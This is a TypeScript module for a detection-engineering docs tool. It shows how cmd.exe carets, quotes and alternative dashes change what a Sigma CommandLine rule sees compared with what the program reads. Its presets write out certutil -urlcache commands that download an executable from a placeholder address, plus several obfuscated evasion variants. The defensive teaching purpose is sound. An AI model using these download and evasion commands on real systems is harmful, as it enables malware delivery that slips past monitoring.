/**
 * What cmd.exe and the program each make of a typed command line, simplified
 * for the docs' command-line explorer. cmd.exe drops a caret outside quotes
 * and keeps the next character, and passes the quotes on. The program's
 * argument parser (CommandLineToArgvW rules, without the backslash cases)
 * splits on spaces outside quotes and drops the quotes.
 */

/** The child's CommandLine, as Sysmon records it, after cmd.exe has read the typed line */
export function afterCmd(typed: string): string {
  let out = "";
  let quoted = false;
  for (let i = 0; i < typed.length; i++) {
    const c = typed[i];
    if (c === '"') quoted = !quoted;
    if (c === "^" && !quoted && i + 1 < typed.length) {
      out += typed[++i];
      continue;
    }
    out += c;
  }
  return out;
}

/** The arguments the program reads */
export function argv(commandLine: string): string[] {
  const args: string[] = [];
  let cur = "";
  let quoted = false;
  let started = false;
  for (const c of commandLine) {
    if (c === '"') {
      quoted = !quoted;
      started = true;
    } else if (/\s/.test(c) && !quoted) {
      if (started) args.push(cur);
      cur = "";
      started = false;
    } else {
      cur += c;
      started = true;
    }
  }
  if (started) args.push(cur);
  return args;
}

/** Dashes windash expands a hyphen to */
export const DASHES = ["-", "/", "\u2013", "\u2014", "\u2015"];

/** Sigma `CommandLine|contains: '-urlcache'`, case-insensitive */
export const containsTest = (cl: string, needle: string) => cl.toLowerCase().includes(needle.toLowerCase());
/** Sigma `CommandLine|contains|windash: '-urlcache'` */
export const windashTest = (cl: string, needle: string) => DASHES.some((d) => containsTest(cl, d + needle.replace(/^-/, "")));
/** What the program reads: an argument that is the switch, with any dash */
export const argTest = (args: string[], name: string) => args.some((a) => DASHES.some((d) => a.toLowerCase() === d + name.toLowerCase()));

export const PRESETS = [
  { id: "plain", label: "plain", typed: "certutil -urlcache -f http://203.0.113.7/a.exe a.exe" },
  { id: "slash", label: "slash", typed: "certutil /urlcache /f http://203.0.113.7/a.exe a.exe" },
  { id: "caret", label: "carets", typed: "c^e^r^t^u^t^i^l -url^cache -f http://203.0.113.7/a.exe a.exe" },
  { id: "quote", label: "quotes", typed: 'certutil -url"cache" -f http://203.0.113.7/a.exe a.exe' },
  { id: "dash", label: "en dash", typed: "certutil \u2013urlcache -f http://203.0.113.7/a.exe a.exe" },
] as const;
